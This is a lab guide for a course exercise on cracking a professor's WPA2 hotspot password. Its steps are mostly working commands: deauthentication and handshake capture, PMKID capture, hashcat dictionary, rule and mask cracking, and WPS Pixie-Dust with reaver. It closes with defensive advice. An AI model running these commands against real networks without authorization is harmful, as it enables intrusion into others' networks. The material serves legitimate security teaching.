# Real Wi-Fi (WPA2) Attack — Techniques Guide

**Authorized lab use only.** Do this only against the access point your professor
sets up for the exercise, with permission. Attacking networks you don't own is
illegal.

Goal: the professor sets a WPA2 password you don't know; you try to recover it.
The app's Phase ⓪ animation is a *simulation* — below are the **real** techniques.

---

## 0. Tools & setup (on the Ubuntu attacker, interface `wlo1`)
```bash
sudo apt install -y aircrack-ng hcxtools hcxdumptool reaver
# hashcat for GPU/CPU cracking:
sudo apt install -y hashcat        # (your GTX 1050 Ti can run it)

# monitor mode — rtw88 keeps the name "wlo1" (no wlo1mon). Kill interfering procs:
sudo airmon-ng check kill
sudo airmon-ng start wlo1
# ... attack ...
# restore normal Wi-Fi afterwards:
sudo airmon-ng stop wlo1 && sudo systemctl restart NetworkManager
```
Wordlist: get **rockyou.txt** (`/usr/share/wordlists/rockyou.txt.gz` on Kali, or
download it). Keep your own growing list too.

---

## Technique 1 — Capture the handshake, crack offline (the standard path)
This is your "big dictionary" idea, done for real.

**1a. Find the target AP** (note its BSSID and channel):
```bash
sudo airodump-ng wlo1
```
**1b. Capture, locked to the AP's channel, writing to a file:**
```bash
sudo airodump-ng --bssid <AP_BSSID> -c <CHANNEL> -w capture wlo1
```
**1c. Force a client to reconnect so you catch the 4-way handshake** (another
terminal; needs a connected client):
```bash
sudo aireplay-ng --deauth 5 -a <AP_BSSID> -c <CLIENT_MAC> wlo1
```
Watch for **"WPA handshake: <BSSID>"** in the airodump header.

**1d. Crack it:**
```bash
# aircrack-ng (CPU, simple):
aircrack-ng -w rockyou.txt -b <AP_BSSID> capture-01.cap

# or hashcat (faster, supports rules/masks): convert first
hcxpcapngtool -o hash.22000 capture-01.cap
hashcat -m 22000 hash.22000 rockyou.txt
```
If the password is in the list → recovered. If it's long and random → it won't
crack in reasonable time (that's the defensive lesson).

---

## Technique 2 — PMKID attack (no client needed)
Grabs a hash straight from the AP, even with nobody connected.
```bash
sudo hcxdumptool -i wlo1 -o dump.pcapng --enable_status=1
# stop after a bit (Ctrl+C), then:
hcxpcapngtool -o pmkid.22000 dump.pcapng
hashcat -m 22000 pmkid.22000 rockyou.txt
```

---

## Technique 3 — Rules & masks (far better than a plain dictionary)
Human passwords are rarely raw dictionary words. hashcat mutates/targets them:
```bash
# rule-based: apply ~64 common mutations to every word (Word -> W0rd, Word123, ...)
hashcat -m 22000 hash.22000 rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# mask (brute force a known shape) — e.g. exactly 8 digits (phone-number style):
hashcat -m 22000 hash.22000 -a 3 ?d?d?d?d?d?d?d?d

# mask — a capitalised word + 4 digits:  ?u?l?l?l?l?l?d?d?d?d
```
Build custom masks with `crunch` when you suspect the password's structure
(e.g. a name + year the professor might use).

---

## Technique 4 — WPS / Pixie-Dust (routers only, not phone hotspots)
If the AP has **WPS enabled** (home routers often do; phone hotspots don't):
```bash
sudo wash -i wlo1                      # list WPS-enabled APs
sudo reaver -i wlo1 -b <AP_BSSID> -K 1 # -K = Pixie-Dust (offline, seconds if vulnerable)
sudo reaver -i wlo1 -b <AP_BSSID> -vv  # online WPS PIN brute force (slower)
```
Pixie-Dust recovers the WPS PIN (and then the WPA key) in seconds on vulnerable
routers — much faster than cracking the passphrase.

---

## Which to use for the professor's hotspot
1. **Is it a phone hotspot?** → no WPS. Use **Technique 1 (handshake + dictionary/
   rules)** or **Technique 2 (PMKID)**.
2. **Is it a Wi-Fi router?** → try **wash**; if WPS is on, **Pixie-Dust (Technique 4)**
   is fastest. Otherwise fall back to Technique 1/3.
3. Always run the dictionary **with rules** (`best64`) — it hugely increases hits.

Practical recommendation: **capture (handshake or PMKID) → `hashcat -m 22000` with
rockyou.txt + best64.rule**. Grow your wordlist with any guesses about the
professor's habits (their name, the course code `CS401`, the year, the room).

---

## Defensive lesson (for the report)
- A **long, random** passphrase (≥ 12 mixed chars) defeats all of the above —
  the keyspace is too large for dictionary, rules, or brute force.
- **Disable WPS** to remove the Pixie-Dust shortcut.
- Use **WPA3 (SAE)**, which resists offline dictionary attacks by design.
- The weakness is almost never the cipher — it's the **password**. Same theme as
  the main project: strong crypto fails on weak keys/passwords.
